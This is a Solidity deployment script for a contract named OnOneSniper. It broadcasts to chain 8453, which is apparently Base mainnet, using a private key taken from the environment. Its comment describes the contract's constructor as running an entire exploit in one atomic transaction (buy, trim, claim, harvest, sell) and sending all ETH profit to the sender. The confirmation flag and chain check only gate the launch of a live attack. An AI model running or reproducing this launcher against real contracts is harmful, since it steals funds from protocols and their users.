// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;
import {OnOneSniper} from "../src/OnOneSniper.sol";

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envString(string calldata) external view returns (string memory);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

/// @notice Guarded broadcast entry for EX-366.
/// Requires env: PRIVATE_KEY, RPC_URL, CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX366.
/// Deploys OnOneSniper with 0.0000049 ETH seed; its constructor executes the entire exploit
/// atomically (activate -> buy -> trim -> claim -> sink harvest -> sell -> optional Stage2)
/// and forwards all ETH profit to the transaction sender.
contract Ex366Script {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 internal constant SEED = 4_900_000_000_000; // 0.0000049 ETH
    event Deployed(address indexed sniper, uint256 seedWei);

    function run() external returns (OnOneSniper sniper) {
        require(block.chainid == 8453, "wrong chain");
        require(bytes(vm.envString("RPC_URL")).length > 0, "RPC_URL missing");
        require(
            keccak256(bytes(vm.envString("CONFIRM_BROADCAST"))) == keccak256(bytes("YES_I_UNDERSTAND_EX366")),
            "set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX366"
        );
        uint256 pk = vm.envUint("PRIVATE_KEY");
        vm.startBroadcast(pk);
        sniper = new OnOneSniper{value: SEED}();
        emit Deployed(address(sniper), SEED);
        vm.stopBroadcast();
    }
}
